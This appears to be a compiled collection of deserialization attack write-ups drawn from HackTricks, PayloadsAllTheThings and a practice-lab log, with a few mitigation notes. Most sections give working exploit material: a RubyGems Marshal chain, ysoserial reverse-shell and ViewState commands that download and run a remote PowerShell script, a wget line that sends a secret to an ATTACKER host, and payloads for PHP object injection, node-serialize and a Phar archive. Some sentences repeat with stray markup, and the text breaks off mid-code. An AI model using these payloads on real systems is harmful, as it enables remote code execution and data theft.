# Deserialization — Techniques

31 step-by-step write-ups.

## Ruby 3.3–4.0 universal RubyGems chain

**Target:** N/A (reference: HACKTRICKS)

A dependency-free chain demonstrated on Ruby `4.0.6` (and reported to work unchanged on `3.3` through `4.0.6`) uses RubyGems code shipped with Ruby. The exact chain needs outbound HTTPS access and a writable destination such as `/tmp`; command execution has the Ruby process privileges and is **not** a local privilege escalation.

The serialized graph is ordered so that the download/write side effect completes before a later `Hash`-key callback evaluates the downloaded Ruby source:ferences)</sup>

The serialized graph is ordered so that the download/write side effect completes before a later `Hash`-key callback evaluates the downloaded Ruby source:

1. Resolving `Gem::SpecFetcher` near the start of `Marshal.load` activates RubyGems autoloading and makes later gadget classes available even in a bare process.
2. A forged `Time` stores a `Gem::URI::Generic` object as its zone. During `Time._load`, `StringValueCStr` calls `to_str`; `Gem::URI::Generic#to_str` aliases `to_s`, which calls `@port.to_s` on an embedded `Gem::RequestSet::Lockfile` downloader.
3. The downloader uses an `s3` URI to reach signing code that emits an HTTPS URL. Traversal components placed in the URI's attacker-controlled port-derived path escape the RubyGems cache, while `Gem::Util.inflate` converts the remote `.rz` response into `/tmp/quick/Marshal.4.8/name-.gemspec`.
4. RubyGems then tries to parse that source file as serialized specification data and raises. This is useful because the file write already happened, and `time_mload` validates the zone inside `rb_rescue`, suppressing the post-write exception so graph reconstruction continues.
5. A `Gem::StubSpecification` with `@loaded_from` set to the written path is restored as a `Hash` key. Hash reconstruction invokes its `hash` method, which reaches `Gem::Specification.load(@loaded_from)`; that method reads the file and evaluates it as Ruby.

The hosted response must be a deflated Ruby program. Make its last expression a valid `Gem::Specification` so the subsequent `name`, `version`, and `platform` accesses succeed and `Marshal.load` can return without the otherwise expected warning/exception:

```bash
cat > payload.rb <<'RUBY'
puts `id`
Gem::Specification.new do |s|
  s.name = "poc"
  s.version = "1.0.0"
end
RUBY
ruby -rrubygems -e 'File.binwrite("poc-id.rz", Gem.deflate(File.binread("payload.rb")))'
```

`Marshal.dump` cannot normally produce a `Time` with an arbitrary object as its zone because `Time#_dump` serializes native state. The generator therefore dumps a placeholder object and replaces its bytes with a `TYPE_USERDEF` (`u`) `Time` entry wrapped by `TYPE_IVAR` (`I`), leaving the already serialized zone gadget after it. Keep the same number and order of symbol definitions on both sides of the replacement because later `TYPE_SYMLINK` entries are positional. Also stub `Gem::StubSpecification#hash` while building the generator-side `Hash`; otherwise the key gadget fires before serialization.

This chain also shows why partially broken gadgets should be retested rather than discarded: RubyGems type checking removed the older `Gem::Version` `to_s` wrapper, and moving Git executable names out of attacker-restorable instance variables removed the older execution sink, but the surviving fetch/write primitive was reusable behind new trigger and evaluation gadgets.

Specific hunting indicators include Marshal blobs naming `Gem::SpecFetcher`, `Time`, `Gem::URI::Generic`, `Gem::RequestSet::Lockfile`, and `Gem::StubSpecification`; HTTPS egress during deserialization; unexpected files below `/tmp/quick/Marshal.4.8/`; or stack traces containing `Time._load`, `Gem::StubSpecification#hash`, and `Gem::Specification.load`.

`Gem::SafeMarshal` was introduced to deserialize a restricted set of RubyGems objects, but the exact version still matters. Research against the Ruby 3.4 prerelease implementation showed that allowlisted `Date` and `Time` object paths could escape the restrictions and re-enter unrestricted `Marshal.load`; consequently, `SafeMarshal` is defense in depth, not a substitute for preventing attacker-controlled bytes from reaching a deserializer. The RubyGems 3.6.2 integration was merged into Ruby immediately before the Ruby 3.4 final release.

- Minimal vulnerable Rails code path:

```ruby
class UserRestoreController < ApplicationController
  def show
    user_data = params[:data]
    if user_data.present?
      deserialized_user = Marshal.load(Base64.decode64(user_data))
      render plain: "OK: #{deserialized_user.inspect}"
    else
      render plain: "No data", status: :bad_request
    end
  end
end
```

- Common gadget classes seen in real chains: `Gem::SpecFetcher`, `Gem::Version`, `Gem::RequestSet::Lockfile`, `Gem::Resolver::GitSpecification`, `Gem::Source::Git`.
- Typical side-effect marker embedded in payloads (executed during unmarshal):

```
*-TmTT="$(id>/tmp/marshal-poc)"any.zip
```

Where it surfaces in real apps:
- Rails cache stores and session stores historically using Marshal
- Background job backends and file-backed object stores
- Any custom persistence or transport of binary object blobs

Industrialized gadget discovery:
- Grep for constructors, `hash`, `_load`, `init_with`, or side-effectful methods invoked during unmarshal
- Use CodeQL’s Ruby unsafe deserialization queries to trace sources → sinks and surface gadgets
- Validate with public multi-format PoCs (JSON/XML/YAML/Marshal)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## WhiteBox

**Target:** N/A (reference: HACKTRICKS)

The source code should be inspected for occurrences of:

1. `TypeNameHandling`
2. `JavaScriptTypeResolver`

The focus should be on serializers that permit the type to be determined by a variable under user control.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Real‑world sink: WSUS AuthorizationCookie & Reporting SOAP → BinaryFormatter/SoapFormatter RCE

**Target:** N/A (reference: HACKTRICKS)

- Affected endpoints:
  - `/SimpleAuthWebService/SimpleAuth.asmx` → GetCookie() AuthorizationCookie decrypted then deserialized with BinaryFormatter.
  - `/ReportingWebService.asmx` → ReportEventBatch and related SOAP ops that reach SoapFormatter sinks; base64 gadget is processed when the WSUS console ingests the event.
- Root cause: attacker‑controlled bytes reach legacy .NET formatters (BinaryFormatter/SoapFormatter) without strict allow‑lists/binders, so gadget chains execute as the WSUS service account (often SYSTEM).

Minimal exploitation (Reporting path):
1) Generate a .NET gadget with ysoserial.net (BinaryFormatter or SoapFormatter) and output base64, for example:

```powershell
# Reverse shell (EncodedCommand) via BinaryFormatter
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -o base64 -c "powershell -NoP -W Hidden -Enc <BASE64_PS>"

# Simple calc via SoapFormatter (test)
ysoserial.exe -g TypeConfuseDelegate -f SoapFormatter -o base64 -c "calc.exe"
```

2) Craft SOAP for `ReportEventBatch` embedding the base64 gadget and POST it to `/ReportingWebService.asmx`.
3) When an admin opens the WSUS console, the event is deserialized and the gadget fires (RCE as SYSTEM).

AuthorizationCookie / GetCookie()
- A forged AuthorizationCookie can be accepted, decrypted, and passed to a BinaryFormatter sink, enabling pre‑auth RCE if reachable.

Public PoC (tecxx/CVE-2025-59287-WSUS) parameters:

```powershell
$lhost = "192.168.49.51"
$lport = 53
$targetURL = "http://192.168.51.89:8530"
```

See [Windows Local Privilege Escalation – WSUS](../../windows-hardening/windows-local-privilege-escalation/README.md)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## React Server Components / react-server-dom-webpack Server Actions Abuse (CVE-2025-55182)

**Target:** N/A (reference: HACKTRICKS)

React Server Components (RSC) rely on `react-server-dom-webpack` (RSDW) to decode server action submissions that are sent as `multipart/form-data`. Each action submission contains:

- `$ACTION_REF_<n>` parts that reference the action being invoked.
- `$ACTION_<n>:<m>` parts whose body is JSON such as `{"id":"module-path#export","bound":[arg0,arg1,...]}`.

In version **19.2.0** the `decodeAction(formData, serverManifest)` helper blindly trusts both the **`id` string** (selecting which module export to call) and the **`bound` array** (the arguments). If an attacker can reach the endpoint that forwards requests to `decodeAction`, they can invoke any exported server action with attacker-controlled parameters even without a React front-end (CVE-2025-55182). The end-to-end recipe is:

1. **Learn the action identifier.** Bundle output, error traces or leaked manifests typically reveal strings like `app/server-actions#generateReport`.
2. **Recreate the multipart payload.** Craft a `$ACTION_REF_0` part and a `$ACTION_0:0` JSON body carrying the identifier and arbitrary arguments.
3. **Let `decodeAction` dispatch it.** The helper resolves the module from `serverManifest`, imports the export, and returns a callable that the server immediately executes.

Example payload hitting `/formaction`:

```http
POST /formaction HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----BOUNDARY

------BOUNDARY
Content-Disposition: form-data; name="$ACTION_REF_0"

------BOUNDARY
Content-Disposition: form-data; name="$ACTION_0:0"

{"id":"app/server-actions#generateReport","bound":["acme","pdf & whoami"]}
------BOUNDARY--
```

Or with curl:

```bash
curl -sk -X POST http://target/formaction \
  -F '$ACTION_REF_0=' \
  -F '$ACTION_0:0={"id":"app/server-actions#generateReport","bound":["acme","pdf & whoami"]}'
```

The `bound` array directly populates the server-action parameters. In the vulnerable lab the gadget looks like:

```javascript
const { exec } = require("child_process");
const util = require("util");
const pexec = util.promisify(exec);

async function generateReport(project, format) {
  const cmd = `node ./scripts/report.js --project=${project} --format=${format}`;
  const { stdout } = await pexec(cmd);
  return stdout;
}
```

Supplying `format = "pdf & whoami"` makes `/bin/sh -c` run the legitimate report generator and then `whoami`, with both outputs delivered inside the JSON action response. Any server action that wraps filesystem primitives, database drivers or other interpreters can be abused the same way once the attacker controls the `bound` data.

An attacker never needs a real React client—any HTTP tool that emits the `$ACTION_*` multipart shape can directly call server actions and chain the resulting JSON output into an RCE primitive.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Real-world example: Everest Forms (WordPress) CVE-2025-52709

**Target:** N/A (reference: HACKTRICKS)

The WordPress plugin **Everest Forms ≤ 3.2.2** tried to be defensive with a helper wrapper but forgot about legacy PHP versions:

```php
function evf_maybe_unserialize($data, $options = array()) {
    if (is_serialized($data)) {
        if (version_compare(PHP_VERSION, '7.1.0', '>=')) {
            // SAFE branch (PHP ≥ 7.1)
            $options = wp_parse_args($options, array('allowed_classes' => false));
            return @unserialize(trim($data), $options);
        }
        // DANGEROUS branch (PHP < 7.1)
        return @unserialize(trim($data));
    }
    return $data;
}
```

On servers that still ran **PHP ≤ 7.0** this second branch led to a classic **PHP Object Injection** when an administrator opened a malicious form submission. A minimal exploit payload could look like:

```
O:8:"SomeClass":1:{s:8:"property";s:28:"<?php system($_GET['cmd']); ?>";}
```

As soon as the admin viewed the entry, the object was instantiated and `SomeClass::__destruct()` got executed, resulting in arbitrary code execution.

**Take-aways**
1. Always pass `['allowed_classes' => false]` (or a strict white-list) when calling `unserialize()`.
2. Audit defensive wrappers – they often forget about the legacy PHP branches.
3. Upgrading to **PHP ≥ 7.x** alone is *not* sufficient: the option still needs to be supplied explicitly.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Modern mitigations you should deploy

**Target:** N/A (reference: HACKTRICKS)

1. **JEP 290 / Serialization Filtering (Java 9+)**  
   Use an allow-list and explicit graph limits:
   ```bash
   -Djdk.serialFilter="com.example.dto.*;java.base/*;maxdepth=5;maxrefs=1000;maxbytes=16384;!*"
   ```
2. **Apply a filter on every untrusted stream, not just globally**:
   ```java
   try (var ois = new ObjectInputStream(input)) {
       var filter = ObjectInputFilter.Config.createFilter(
           "com.example.dto.*;java.base/*;maxdepth=5;maxrefs=1000;!*"
       );
       ois.setObjectInputFilter(filter);
       return (Message) ois.readObject();
   }
   ```
3. **JEP 415 (Java 17+) Context-Specific Filter Factories**  
   Prefer this when the same JVM has multiple deserialization contexts (RMI, cache replication, message consumers, admin-only imports) and each one needs a different allow-list.
4. **Keep `readObject()` boring**  
   Only call `defaultReadObject()` / explicit field reads, then perform strict invariant checks. Do not do I/O, logging that dereferences attacker-controlled objects, dynamic lookups, or method calls on deserialized sub-objects.
5. **If possible, remove Java native serialization from the design**  
   The Aerospike fix is a good model: when the feature is not essential, deleting `readObject()` / `writeObject()` usage is often safer than trying to maintain perfect filters forever.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Reminder: Which methods are implicitly invoked during deserialization?

**Target:** N/A (reference: HACKTRICKS)

1. `readObject()` – class-specific read logic (if implemented and *private*).
2. `readResolve()` – can replace the deserialized object with another one.
3. `validateObject()` – via `ObjectInputValidation` callbacks.
4. `readExternal()` – for classes implementing `Externalizable`.
5. Constructors and field initializers of serializable classes are not executed. However, the no-argument constructor of the first non-serializable superclass does run, and records use their canonical constructor.

Any method in that chain that ends up invoking attacker-controlled data (command execution, JNDI lookups, reflection, etc.) turns the deserialization routine into an RCE gadget.

The following example defines a serializable **`Person`** class with a private `readObject()` method, which Java invokes while deserializing an instance of that class.\
In the example, the **readObject** function of the class Person calls the function `eat()` of his pet and the function `eat()` of a Dog (for some reason) calls a **calc.exe**. **We are going to see how to serialize and deserialize a Person object to execute this calculator:**

**The following example is from <https://medium.com/@knownsec404team/java-deserialization-tool-gadgetinspector-first-glimpse-74e99e493649>**

```java
import java.io.Serializable;
import java.io.*;

public class TestDeserialization {
    interface Animal {
        public void eat();
    }
    //Class must implements Serializable to be serializable
    public static class Cat implements Animal,Serializable {
        @Override
        public void eat() {
            System.out.println("cat eat fish");
        }
    }
    //Class must implements Serializable to be serializable
    public static class Dog implements Animal,Serializable {
        @Override
        public void eat() {
            try {
                Runtime.getRuntime().exec("calc");
            } catch (IOException e) {
                e.printStackTrace();
            }
            System.out.println("dog eat bone");
        }
    }
    //Class must implements Serializable to be serializable
    public static class Person implements Serializable {
        private Animal pet;
        public Person(Animal pet){
            this.pet = pet;
        }
        //readObject implementation, will call the readObject from ObjectInputStream  and then call pet.eat()
        private void readObject(java.io.ObjectInputStream stream)
                throws IOException, ClassNotFoundException {
            pet = (Animal) stream.readObject();
            pet.eat();
        }
    }
    public static void GeneratePayload(Object instance, String file)
            throws Exception {
        //Serialize the constructed payload and write it to the file
        File f = new File(file);
        ObjectOutputStream out = new ObjectOutputStream(new FileOutputStream(f));
        out.writeObject(instance);
        out.flush();
        out.close();
    }
    public static void payloadTest(String file) throws Exception {
        //Read the written payload and deserialize it
        ObjectInputStream in = new ObjectInputStream(new FileInputStream(file));
        Object obj = in.readObject();
        System.out.println(obj);
        in.close();
    }
    public static void main(String[] args) throws Exception {
        // Example to call Person with a Dog
        Animal animal = new Dog();
        Person person = new Person(animal);
        GeneratePayload(person,"test.ser");
        payloadTest("test.ser");
        // Example to call Person with a Cat
        //Animal animal = new Cat();
        //Person person = new Person(animal);
        //GeneratePayload(person,"test.ser");
        //payloadTest("test.ser");
    }
}
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## `readObject()` anti-patterns that still create gadget entrypoints

**Target:** N/A (reference: HACKTRICKS)

Even if your class itself is not an obvious RCE gadget, the following patterns are enough to make it exploitable when attacker-controlled objects are embedded in the graph:

1. Calling overridable methods or interface methods from `readObject()` (`pet.eat()` in the PoC above is the classic example).
2. Performing lookups, reflection, class loading, expression evaluation, or JNDI operations during deserialization.
3. Iterating over attacker-controlled collections or maps, which may trigger `hashCode()`, `equals()`, comparators, or transformers as side effects.
4. Registering `ObjectInputValidation` callbacks that perform dangerous post-processing.
5. Assuming “private `readObject()`” is enough protection. It only controls dispatch semantics; it does **not** make deserialization safe.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Test Cases

**Target:** N/A (reference: HACKTRICKS)

The image is a table detailing different configurations for ViewState in ASP.NET based on the .NET framework version. Here's a summary of the content:

1. For **any version of .NET**, when both MAC and Encryption are disabled, a MachineKey is not required, and thus there's no applicable method to identify it.
2. For **versions below 4.5**, if MAC is enabled but Encryption is not, a MachineKey is required. The method to identify the MachineKey is referred to as "Blacklist3r."
3. For **versions below 4.5**, regardless of whether MAC is enabled or disabled, if Encryption is enabled, a MachineKey is needed. Identifying the MachineKey is a task for "Blacklist3r - Future Development."
4. For **versions 4.5 and above**, all combinations of MAC and Encryption (whether both are true, or one is true and the other is false) necessitate a MachineKey. The MachineKey can be identified using "Blacklist3r."
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Exploiting recycled `<machineKey>` values at scale

**Target:** N/A (reference: HACKTRICKS)

Ink Dragon (2025) demonstrated how dangerous it is when administrators **copy the sample `<machineKey>` blocks published in Microsoft docs, StackOverflow answers or vendor blogs**. Once a single target leaks or reuses those keys across the farm, every other ASP.NET page that trusts ViewState can be hijacked remotely without any additional vulnerability.

1. **Build a candidate wordlist** with the leaked `validationKey`/`decryptionKey` pairs (e.g. scrape public repos, Microsoft blog posts, or keys recovered from one host in the farm) and feed it to Blacklist3r/Badsecrets:

```bash
   AspDotNetWrapper.exe --keypath reused_machinekeys.txt --url https://target/_layouts/15/ToolPane.aspx --decrypt --purpose=viewstate --modifier=<VIEWSTATEGENERATOR>
   # or let Badsecrets spray the list
   bbot -f subdomain-enum -m badsecrets --badsecrets-keylist reused_machinekeys.txt -t sharepoint.customer.tld
   ```

The tooling repeatedly signs a benign `__VIEWSTATE` blob with each candidate key until the server accepts the MAC, proving the key is valid.
2. **Forge the malicious ViewState** once the key pair is known. If encryption is disabled you only need the `validationKey`. If encryption is enabled, include the matching `decryptionKey` so the payload survives the decrypt → deserialize path:

```bash
   ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "powershell -c iwr http://x.x.x.x/a.ps1|iex" \
      --validationkey "$VALIDATION" --decryptionkey "$DECRYPTION" --validationalg="SHA1" --generator=<VIEWSTATEGENERATOR>
   ```

Operators often embed disk-resident launchers (e.g. PrintNotifyPotato, ShadowPad loaders, etc.) straight in the payload because it executes as the IIS worker (`w3wp.exe`).
3. **Pivot laterally** by recycling the same `<machineKey>` across sibling SharePoint/IIS nodes. Once one server is compromised you can replay the key to hit every other server that never rotated its configuration.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Reliable Burp workflow

**Target:** N/A (reference: HACKTRICKS)

Use a differential sequence rather than interpreting a single missing interaction. In Intruder, select the complete serialized value, supply class names as the payload list, and add the `ClassName to GadgetProbe` payload processor **before** transport processors such as Base64 and URL encoding. GadgetProbe polls its own Collaborator context and records positive class names in its tab.

1. Send an ordinary URLDNS payload with a unique hostname to validate the insertion point, decoding layers, Java deserialization path and DNS egress.
2. Probe a stable JRE class such as `java.lang.String` as a known-positive GadgetProbe control.
3. Probe a randomized nonexistent package/class as a known-negative control.
4. Only enumerate third-party candidates when the positive controls call back and the negative control does not. Use fresh callback names when repeating tests to reduce resolver-cache ambiguity.
5. Use **Copy Detect Library Wordlist** and **Detect Library Versions** to combine positive and negative marker classes into the version ranges supported by the extension.

For a non-HTTP transport, use GadgetProbe as a Java library and serialize the returned object with the protocol-specific framing or encoding:sup>[[9]](#references)</sup>

For a non-HTTP transport, use GadgetProbe as a Java library and serialize the returned object with the protocol-specific framing or encoding:

```java
GadgetProbe gp = new GadgetProbe("oast.example");
Object probe = gp.getObject(
    "org.apache.commons.collections.functors.InvokerTransformer");

try (ObjectOutputStream out = new ObjectOutputStream(
        new FileOutputStream("probe.bin"))) {
    out.writeObject(probe);
}
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Example attack chain recap (CVE-2025-10035)

**Target:** N/A (reference: HACKTRICKS)

1) Pre-auth token minting via error handler:

```http
GET /goanywhere/license/Unlicensed.xhtml/watchTowr?javax.faces.ViewState=watchTowr&GARequestAction=activate
```

Receive 302 with bundle=... and ASESSIONID=...; decrypt bundle offline to recover GUID.

2) Reach the sink pre-auth with same cookie:

```http
POST /goanywhere/lic/accept/<GUID> HTTP/1.1
Cookie: ASESSIONID=<value>
Content-Type: application/x-www-form-urlencoded

bundle=<attacker-controlled-bytes>
```

3) RCE requires a correctly signed SignedObject wrapping a gadget chain. Researchers could not bypass signature verification; exploitation hinges on access to a matching private key or a signing oracle.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## CVE-2025-54068 – RCE without `APP_KEY`

**Target:** N/A (reference: HACKTRICKS)

According to the vendor advisory, the issue affects Livewire v3 (>= 3.0.0-beta.1 and <= 3.6.3) and is unique to v3.

`updates` are merged into component state **after** the snapshot checksum is validated. If a property inside the snapshot is (or becomes) a synthetic tuple, Livewire reuses its meta while hydrating the attacker-controlled update value:

```php
protected function hydrateForUpdate($raw, $path, $value, $context)
{
    $meta = $this->getMetaForPath($raw, $path);
    if ($meta) {
        return $this->hydrate([$value, $meta], $context, $path);
    }
}
```

Exploit recipe:

1. Find a Livewire component with an untyped public property (e.g., `public $count;`).
2. Send an update that sets that property to `[]`. The next snapshot now stores it as `[[], {"s": "arr"}]`.

A minimal type-juggling flow looks like this:

```http
   POST /livewire/update
   ...
   "updates": {"count": []}
   ```

Then the next snapshot stores a tuple that keeps the `arr` synthesizer metadata:

```json
   "count": [[], {"s": "arr"}]
   ```

3. Craft another `updates` payload where that property contains a deeply nested array embedding tuples such as `[ <payload>, {"s":"clctn","class":"GuzzleHttp\\Psr7\\FnStream"} ]`.
4. During recursion, `hydrate()` evaluates each nested child independently, so attacker-chosen synth keys/classes are honoured even though the outer tuple and checksum never changed.
5. Reuse the same `CollectionSynth`/`FormObjectSynth` primitives to instantiate a Queueable gadget whose `$chained[0]` contains the phpggc payload. Livewire processes the forged updates, invokes `dispatchNextJobInChain()`, and reaches `system(<cmd>)` without knowing `APP_KEY`.

Key reasons this works:

- `updates` are not covered by the snapshot checksum.
- `getMetaForPath()` trusts whichever synth metadata already existed for that property even if the attacker previously forced it to become a tuple via weak typing.
- Recursion plus weak typing lets each nested array be interpreted as a brand new tuple, so arbitrary synth keys and arbitrary classes eventually reach hydration.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Forging snapshots when `APP_KEY` is known

**Target:** N/A (reference: HACKTRICKS)

1. Capture a legitimate `/livewire/update` request and decode `components[0].snapshot`.
2. Inject nested tuples that point to gadget classes and recompute `checksum = hash_hmac('sha256', json_encode(snapshot_without_checksum), APP_KEY)`.
3. Re-encode the snapshot, keep `_token`/`memo` untouched, and replay the request.

A minimal proof of execution uses **Guzzle's `FnStream`** and **Flysystem's `ShardedPrefixPublicUrlGenerator`**. One tuple instantiates `FnStream` with constructor data `{ "__toString": "phpinfo" }`, the next instantiates `ShardedPrefixPublicUrlGenerator` with `[FnStreamInstance]` as `$prefixes`. When Flysystem casts each prefix to `string`, PHP invokes the attacker-provided `__toString` callable, calling any function without arguments.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## From function calls to full RCE

**Target:** N/A (reference: HACKTRICKS)

Leveraging Livewire's instantiation primitives, Synacktiv adapted phpggc's `Laravel/RCE4` chain so that hydration boots an object whose public Queueable state triggers deserialization:

1. **Queueable trait** – any object using `Illuminate\Bus\Queueable` exposes public `$chained` and executes `unserialize(array_shift($this->chained))` in `dispatchNextJobInChain()`.
2. **BroadcastEvent wrapper** – `Illuminate\Broadcasting\BroadcastEvent` (ShouldQueue) is instantiated via `CollectionSynth` / `FormObjectSynth` with public `$chained` populated.
3. **phpggc Laravel/RCE4Adapted** – the serialized blob stored in `$chained[0]` builds `PendingBroadcast -> Validator -> SerializableClosure\Serializers\Signed`. `Signed::__invoke()` finally calls `call_user_func_array($closure, $args)` enabling `system($cmd)`.
4. **Stealth termination** – by handing a second `FnStream` callable such as `[new Laravel\Prompts\Terminal(), 'exit']`, the request ends with `exit()` instead of a noisy exception, keeping the HTTP response clean.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## PHPUnit PHPT coverage deserialization (CI/CD entrypoint)

**Target:** N/A (reference: HACKTRICKS)

`phpunit` before **8.5.52 / 9.6.34 / 10.5.63 / 11.5.50 / 12.5.8** (CVE-2026-24765) unserialized arbitrary PHP objects from `.coverage` files produced by the **PHPT runner**. In CI pipelines where untrusted contributors can push tests, dropping a crafted `.coverage` file triggers deserialization as soon as the suite runs — no web access needed.

**Attack flow**

1. Place a malicious `.coverage` file in the repo (or artifact) containing a serialized gadget that exists in the test dependencies (e.g., a Monolog or Guzzle chain from phpggc).
2. Submit a PR; when CI executes `phpunit --configuration phpunit.xml`, the PHPT runner reads the coverage file and deserializes the gadget, giving **RCE inside the runner container**.
3. This is especially nasty when tests mount CI secrets (cloud creds, deployment keys).

**Minimal malicious coverage stub** (drop alongside a PHPT test):
```php
<?php
$payload = file_get_contents('php://stdin'); // serialized gadget from phpggc
file_put_contents('exploit.coverage', $payload);
```
Run the PHPT so phpunit consumes `exploit.coverage`.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Triggering the gadget via `phar://` in html2pdf `<cert>` tags

**Target:** N/A (reference: HACKTRICKS)

`spipu/html2pdf` (≤5.3.0) wraps TCPDF and exposes a custom `<cert>` block whose `src`/`privkey` attributes are validated with plain `file_exists()`. On PHP < 8.0 any filesystem function that touches a `phar://` URL causes the Phar metadata to be unserialized. By storing the malicious TCPDF object above inside a Phar archive you gain a reliable POP even if the application never calls `unserialize()` itself.

1. Craft a Phar with `phar.readonly=0`, set the stub/manifest to look like an image (e.g. rename `archive.phar` to `archive.png`), and store the serialized TCPDF object in the Phar metadata.
2. Upload/place the file somewhere reachable such as `/tmp/user_files/user_1/archive.png`.
3. Submit HTML containing the CERT tag so html2pdf resolves the attacker-controlled path:

```html
<cert src="phar:///tmp/user_files/user_1/archive.png"
      privkey="phar:///tmp/user_files/user_1/archive.png" />
```

The call to `file_exists()` deserializes the metadata, instantiates TCPDF, and its destructor deletes the chosen file, turning html2pdf into a powerful `phar://` entry point. Version 5.3.1 added `Security::checkValidPath()` to block unapproved schemes, so legacy deployments remain attractive.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Merge on Attributes — Explanation

**Target:** N/A (reference: HACKTRICKS)

1. **Privilege Escalation**: The `authorize` method checks if `to_s` returns "Admin." By injecting a new `to_s` attribute through JSON, an attacker can make the `to_s` method return "Admin," granting unauthorized privileges.
2. **Remote Code Execution**: In `health_check`, `instance_eval` executes methods listed in `protected_methods`. If an attacker injects custom method names (like `"puts 1"`), `instance_eval` will execute it, leading to **remote code execution (RCE)**.
   1. This is only possible because there is a **vulnerable `eval` instruction** executing the string value of that attribute.
3. **Impact Limitation**: This vulnerability only affects individual instances, leaving other instances of `User` and `Admin` unaffected, thus limiting the scope of exploitation.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Bscp practice exam admin prefs gzip base64 java deserializat

**Target:** N/A (reference: LEARNED)

();
- Cookie is only sent to /admin; GET /admin (authenticated) is the trigger.
- The thrown exception message is rendered into the 500 body inside .... THIS IS THE KEY ORACLE.

METHOD
1. Garbage cookie -> 500 "Not in GZIP format". Proves the server REQUIRES gzip: a raw un-gzipped serialized object will not deserialize.
2. Build a ysoserial payload and wrap it IDENTICALLY: payload.ser -> gzip -> base64 -> URL-encode -> send as admin-prefs.
3. Gadget selection on THIS target (modern JDK; commons-collections 4 absent; commons-collections 3.x present):
   - CommonsCollections1 / CC3 -> 500 "java.lang.Override missing element entrySet" = AnnotationInvocationHandler chain patched on modern JDK. DEAD END.
   - CommonsCollections2 / CC4 -> 500 ClassNotFoundException org.apache.commons.collections4.comparators.TransformingComparator = commons-collections4 not on classpath. DEAD END.
   - CommonsCollections6 / CC7 / CommonsBeanutils1 -> chain RUNS. Error becomes "java.lang.ClassCastException: Cannot cast java.util.HashSet to lab.actions.common.serializable.AdminPrefs".
   - All others tested were ClassNotFound (bsh, clojure, hibernate, myfaces, rome, spring-core SerializableTypeWrapper, commons-collections4) or StreamCorrupted (c3p0) or patched (Jdk7u21 "Non-annotation type in annotation serial stream").
4. DIAGNOSTIC RULE for a sink whose outer object type is enforced: a ClassCastException naming the expected type (AdminPrefs) is the SUCCESS signal — the gadget executed during readObject, only the final cast failed. "Class not found" or "Override missing element" = gadget unusable. Distinguish these before concluding the sink is unexploitable.
5. Runtime.exec(String) with NO shell (StringTokenizer whitespace split). $(...) and redirection do NOT work. Use a space-free brace-expansion trick:
     bash -c {echo,<base64-of-script>}|{base64,-d}|bash
   Bash expands {echo,<b64>} -> "echo <b64>" and {base64,-d} -> "base64 -d", yielding: echo <b64> | base64 -d | bash. Exactly two spaces in the whole command string (after bash and after -c). Base64 alphabet is brace/comma/space-free and glob-free.
6. EXFIL. The exploit server logs only method/path/status/UA, NOT POST bodies, so blind --post-file yields nothing. Put the secret in the URL PATH instead. Inner script:
     wget -qO- http://ATTACKER/exfil/$(cat /home/carlos/secret|base64 -w0)
   The target's wget (UA "Wget/1.20.3 (linux-gnu)") fetches /exfil/<base64 secret>, which is visible in the exploit-server access log.
7. Result on this instance: /home/carlos/secret = solution-ak2SAWpN33p4aSjlZPci5tBgvdV84p3B -> POST /submitSolution answer=<it> -> {"correct":true}; banner flips is-notsolved -> is-solved.
Root cause: N/A (reference technique, no target context)

---

## node-serialize

**Target:** N/A (reference: PATT)

> An issue was discovered in the node-serialize package 0.0.4 for Node.js. Untrusted data passed into the `unserialize()` function can be exploited to achieve arbitrary code execution by passing a JavaScript Object with an Immediately Invoked Function Expression (IIFE).

1. Generate a serialized payload

    ```js
    var y = {
        rce : function(){
            require('child_process').exec('ls /', function(error,
            stdout, stderr) { console.log(stdout) });
        },
    }
    var serialize = require('node-serialize');
    console.log("Serialized: \n" + serialize.serialize(y));
    ```

2. Add bracket `()` to force the execution

    ```js
    {"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('ls /', function(error,stdout, stderr) { console.log(stdout) });}()"}
    ```

3. Send the payload
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Phar Deserialization

**Target:** N/A (reference: PATT)

Using `phar://` wrapper, one can trigger a deserialization on the specified file like in `file_get_contents("phar://./archives/app.phar")`.

A valid PHAR includes four elements:

1. **Stub**: The stub is a chunk of PHP code which is executed when the file is accessed in an executable context. At a minimum, the stub must contain `__HALT_COMPILER();` at its conclusion. Otherwise, there are no restrictions on the contents of a Phar stub.
2. **Manifest**: Contains metadata about the archive and its contents.
3. **File Contents**: Contains the actual files in the archive.
4. **Signature**(optional): For verifying archive integrity.

* Example of a Phar creation in order to exploit a custom `PDFGenerator`.

```php
    <?php
    class PDFGenerator { }

//Create a new instance of the Dummy class and modify its property
    $dummy = new PDFGenerator();
    $dummy->callback = "passthru";
    $dummy->fileName = "uname -a > pwned"; //our payload

// Delete any existing PHAR archive with that name
    @unlink("poc.phar");

// Create a new archive
    $poc = new Phar("poc.phar");

// Add all write operations to a buffer, without modifying the archive on disk
    $poc->startBuffering();

// Set the stub
    $poc->setStub("<?php echo 'Here is the STUB!'; __HALT_COMPILER();");

/* Add a new file in the archive with "text" as its content*/
    $poc["file"] = "text";
    // Add the dummy object to the metadata. This will be serialized
    $poc->setMetadata($dummy);
    // Stop buffering and write changes to disk
